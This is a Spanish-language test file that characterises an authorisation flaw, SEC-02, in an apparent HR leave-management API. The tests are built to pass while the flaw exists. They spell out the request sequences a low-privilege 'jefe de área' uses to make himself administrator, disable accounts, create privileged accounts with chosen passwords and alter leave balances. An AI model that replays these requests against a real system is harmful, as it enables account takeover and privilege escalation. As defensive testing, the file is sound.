// ════════════════════════════════════════════════════════════════════════
// CARACTERIZACIÓN DE VULNERABILIDAD — SEC-02 (02C.1). NO ES UNA REGLA DE
// NEGOCIO. Estas pruebas PASAN MIENTRAS LA VULNERABILIDAD EXISTE: afirman
// que el ataque tiene éxito (HTTP 2xx + efecto verificado en la BD).
// Cuando se corrija SEC-02, deben FALLAR; entonces se sustituyen por la
// regresión indicada en `trasCorreccion` (decisión del PO, D-01..D-03 en
// decisions/authorization-matrix.md). No se usan `todo`/`skip`: el
// ejecutor exige 0 pruebas omitidas.
//
// SEC-02: escrituras administrativas protegidas solo con requireFirmante
// (tipo_usuario = FIRMANTE en el token). Cualquier firmante —p. ej. un
// JEFE DE AREA sin funciones UATH— las ejecuta.
//
// Atacante: JEFE DE AREA FICTICIO (cargo JEFE DE AREA, no UATH). Control
// previo en cada prueba: el mismo token recibe 403 en una ruta
// requireCargo([ASISTENTE_UATH]), es decir, no es personal UATH.
// ════════════════════════════════════════════════════════════════════════
import "../../support/aislamiento.js";

import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { sinPg } from "../../support/bd.js";
import { iniciarEscenario, ID, CARGO, UNIDAD } from "../../support/escenario-auth.js";

const RUTA_UATH = "/api/permisos/configuracion-notificaciones"; // requireCargo([ASISTENTE_UATH])
const RUTA_RESPONSABLE = "/api/acciones/numeracion/proximo"; // requireCargo([RESPONSABLE_UATH, ADMIN])

describe("[VULN SEC-02] escrituras administrativas con solo requireFirmante — caracterización", () => {
  let e;
  let atacante;
  before(async () => {
    if (sinPg) return;
    e = await iniciarEscenario();
    atacante = await e.sesion(ID.jefeArea);
  });
  after(async () => { await e?.cerrar(); });

  const control = async (token) =>
    assert.equal((await e.pedir("GET", RUTA_UATH, { token })).status, 403, "control: el atacante no es UATH");

  test("[VULN SEC-02.1] un jefe de área se asigna el cargo ADMINISTRADOR DEL SISTEMA (PUT /api/firmantes/:id) y obtiene privilegios de admin", { skip: sinPg }, async (t) => {
    await control(atacante);
    assert.equal((await e.pedir("GET", "/api/auditoria", { token: atacante })).status, 403, "control: sin admin");

    const r = await e.pedir("PUT", `/api/firmantes/${ID.jefeArea.id}`, { token: atacante, body: { cargo: "ADMINISTRADOR DEL SISTEMA" } });
    assert.equal(r.status, 200);
    const { rows } = await e.sql("SELECT cargo_id FROM core.firmante WHERE id = $1", [ID.jefeArea.id]);
    assert.equal(rows[0].cargo_id, CARGO.ADMIN, "efecto en BD: cargo administrador");

    // Con el MISMO token: requireCargo consulta la BD → bypass de admin.
    assert.equal((await e.pedir("GET", RUTA_UATH, { token: atacante })).status, 200);
    // Nuevo login: es_admin = true → requireAdmin.
    const nuevo = await e.login(ID.jefeArea);
    assert.equal(nuevo.claims.es_admin, true);
    assert.equal((await e.pedir("GET", "/api/auditoria", { token: nuevo.token })).status, 200);
    t.diagnostic("VULN-REPRODUCIDA SEC-02.1 escalada jefe de área → administrador del sistema");
    // trasCorreccion: 403 y cargo sin cambios (D-01).
    await e.sql("UPDATE core.firmante SET cargo_id = $2 WHERE id = $1", [ID.jefeArea.id, CARGO.JEFE_AREA]);
  });

  test("[VULN SEC-02.2] un jefe de área desactiva la cuenta de un Asistente UATH (PUT /api/firmantes/:id)", { skip: sinPg }, async (t) => {
    await control(atacante);
    assert.equal((await e.login(ID.asistente2)).status, 200, "control: la víctima inicia sesión");
    const r = await e.pedir("PUT", `/api/firmantes/${ID.asistente2.id}`, { token: atacante, body: { activo: false } });
    assert.equal(r.status, 200);
    assert.equal((await e.login(ID.asistente2)).status, 403, "efecto: la víctima ya no inicia sesión");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.2 desactivación de cuenta UATH por un jefe de área");
    // trasCorreccion: 403 y víctima activa (D-01).
    await e.sql("UPDATE core.firmante SET activo = true WHERE id = $1", [ID.asistente2.id]);
  });

  test("[VULN SEC-02.3] un jefe de área crea un firmante RESPONSABLE DE LA UATH con clave elegida (POST /api/firmantes/uath)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const cuenta = { cedula: "9999999931", nombre: "CUENTA CREADA POR ATACANTE FICTICIO", password: "Atacante#2026", cargo: "RESPONSABLE DE LA UATH" };
    const r = await e.pedir("POST", "/api/firmantes/uath", { token: atacante, body: cuenta });
    assert.equal(r.status, 201);
    const nueva = await e.login(cuenta.cedula, cuenta.password);
    assert.equal(nueva.status, 200);
    assert.equal(nueva.claims.cargo_id, CARGO.RESPONSABLE_UATH);
    assert.equal((await e.pedir("GET", RUTA_RESPONSABLE, { token: nueva.token })).status, 200, "efecto: privilegios de Responsable UATH");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.3 alta de cuenta Responsable UATH por un jefe de área");
    // trasCorreccion: 403 y sin firmante creado (D-01).
  });

  test("[VULN SEC-02.4] un jefe de área modifica el saldo de permisos de un servidor de otra unidad (PUT /api/permisos/saldos/:id)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const { rows } = await e.sql("SELECT id, horas_usadas FROM core.saldo_permiso WHERE servidor_id = $1", [ID.servidor1.servidorId]);
    assert.equal(Number(rows[0].horas_usadas), 8);
    const r = await e.pedir("PUT", `/api/permisos/saldos/${rows[0].id}`, {
      token: atacante,
      body: { horas_totales: 120, horas_usadas: 0, descripcion: "AJUSTE FICTICIO" },
    });
    assert.equal(r.status, 200);
    const despues = await e.sql("SELECT horas_usadas FROM core.saldo_permiso WHERE id = $1", [rows[0].id]);
    assert.equal(Number(despues.rows[0].horas_usadas), 0, "efecto: saldo alterado");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.4 alteración de saldo ajeno por un jefe de área");
    // trasCorreccion: 403 y saldo sin cambios (D-02).
  });

  test("[VULN SEC-02.5] un jefe de área desactiva la cuenta de un servidor (PUT /api/permisos/usuarios-servidor/:id)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const { rows } = await e.sql("SELECT id FROM core.usuario_servidor WHERE servidor_id = $1", [ID.servidor2.servidorId]);
    assert.equal((await e.login(ID.servidor2)).status, 200);
    const r = await e.pedir("PUT", `/api/permisos/usuarios-servidor/${rows[0].id}`, { token: atacante, body: { activo: false } });
    assert.equal(r.status, 200);
    assert.equal((await e.login(ID.servidor2)).status, 403, "efecto: el servidor ya no inicia sesión");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.5 desactivación de cuenta de servidor por un jefe de área");
    await e.sql("UPDATE core.usuario_servidor SET activo = true WHERE id = $1", [rows[0].id]);
  });

  test("[VULN SEC-02.6] un jefe de área crea la cuenta de un servidor sin usuario con clave elegida y entra como él (POST /api/permisos/usuarios-servidor)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const sv = await e.sql(
      `INSERT INTO core.servidor (numero_identificacion, nombres, estado_servidor, origen, email, fecha_ingreso, dias_vacacion_anual, activo)
       VALUES ('9999999941', 'SERVIDOR FICTICIO SIN CUENTA A', 'ACTIVO', 'manual', 'sincuenta-a@sith.test', '2024-01-02', 30, true) RETURNING id`,
    );
    const r = await e.pedir("POST", "/api/permisos/usuarios-servidor", {
      token: atacante,
      body: { servidor_id: sv.rows[0].id, password: "Atacante#2026" },
    });
    assert.equal(r.status, 201);
    const suplantado = await e.login("9999999941", "Atacante#2026");
    assert.equal(suplantado.status, 200);
    assert.equal(suplantado.claims.servidor_id, sv.rows[0].id, "efecto: sesión como el servidor");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.6 toma de cuenta de servidor sin usuario");
    // trasCorreccion: 403 (D-02).
  });

  test("[VULN SEC-02.7] un jefe de área reasigna la jefatura de otra unidad (PUT /api/permisos/jefes/:unidadId)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const r = await e.pedir("PUT", `/api/permisos/jefes/${UNIDAD.ENFERMERIA}`, {
      token: atacante,
      body: { jefe_id: ID.jefeArea.id, jefe_superior_id: ID.jefeArea.id },
    });
    assert.equal(r.status, 200);
    const { rows } = await e.sql("SELECT jefe_id, jefe_superior_id FROM core.unidad_organica WHERE id = $1", [UNIDAD.ENFERMERIA]);
    assert.deepEqual([rows[0].jefe_id, rows[0].jefe_superior_id], [ID.jefeArea.id, ID.jefeArea.id], "efecto: jerarquía de aprobación alterada");
    // Consecuencia: ahora ve el cronograma de un servidor de ENFERMERÍA (antes 403).
    const crono = await e.pedir("GET", `/api/cronograma-vacaciones/servidor/${ID.servidor1.servidorId}`, { token: atacante });
    assert.equal(crono.status, 200);
    t.diagnostic("VULN-REPRODUCIDA SEC-02.7 reasignación de jefatura de otra unidad");
    // trasCorreccion: 403 y jefatura sin cambios (D-03).
    await e.sql("UPDATE core.unidad_organica SET jefe_id = $2, jefe_superior_id = $3 WHERE id = $1", [UNIDAD.ENFERMERIA, ID.director.id, ID.admin.id]);
  });

  test("[VULN SEC-02.8] un jefe de área crea un JEFE DE AREA con clave elegida y lo asigna a otra unidad (POST /api/permisos/jefes-firmante)", { skip: sinPg }, async (t) => {
    await control(atacante);
    const r = await e.pedir("POST", "/api/permisos/jefes-firmante", {
      token: atacante,
      body: { cedula: "9999999932", nombre: "JEFE CREADO POR ATACANTE FICTICIO", password: "Atacante#2026", unidad_organica_id: UNIDAD.ENFERMERIA },
    });
    assert.equal(r.status, 201);
    const nuevo = await e.login("9999999932", "Atacante#2026");
    assert.equal(nuevo.status, 200);
    assert.equal(nuevo.claims.es_jefe, true);
    const { rows } = await e.sql("SELECT jefe_id FROM core.unidad_organica WHERE id = $1", [UNIDAD.ENFERMERIA]);
    assert.equal(rows[0].jefe_id, nuevo.claims.sub, "efecto: la unidad queda a cargo de la cuenta creada");
    t.diagnostic("VULN-REPRODUCIDA SEC-02.8 alta de jefe con clave conocida y asignación de unidad");
    await e.sql("UPDATE core.unidad_organica SET jefe_id = $2 WHERE id = $1", [UNIDAD.ENFERMERIA, ID.director.id]);
  });

  test("[VULN SEC-02.9] un jefe de área crea cuentas masivas con contraseña = cédula (POST /api/auth/crear-cuentas-masivo)", { skip: sinPg }, async (t) => {
    await control(atacante);
    await e.sql(
      `INSERT INTO core.servidor (numero_identificacion, nombres, estado_servidor, origen, email, fecha_ingreso, dias_vacacion_anual, activo)
       VALUES ('9999999942', 'SERVIDOR FICTICIO SIN CUENTA B', 'ACTIVO', 'manual', 'sincuenta-b@sith.test', '2024-01-02', 30, true)`,
    );
    const r = await e.pedir("POST", "/api/auth/crear-cuentas-masivo", { token: atacante, body: {} });
    assert.equal(r.status, 200);
    assert.ok(r.json.creados >= 1);
    const conCedula = await e.login("9999999942", "9999999942");
    assert.equal(conCedula.status, 200, "efecto: cualquiera que conozca la cédula inicia sesión");
    // SEC-09 (relacionado): la columna tiene DEFAULT true; el cliente exige cambiarla.
    assert.equal(conCedula.json.firmante.debe_cambiar_password, true);
    t.diagnostic("VULN-REPRODUCIDA SEC-02.9 creación masiva de cuentas por un jefe de área (clave = cédula)");
    // trasCorreccion: 403 (D-02); contraseña inicial no derivable de la cédula (SEC-09).
  });
});
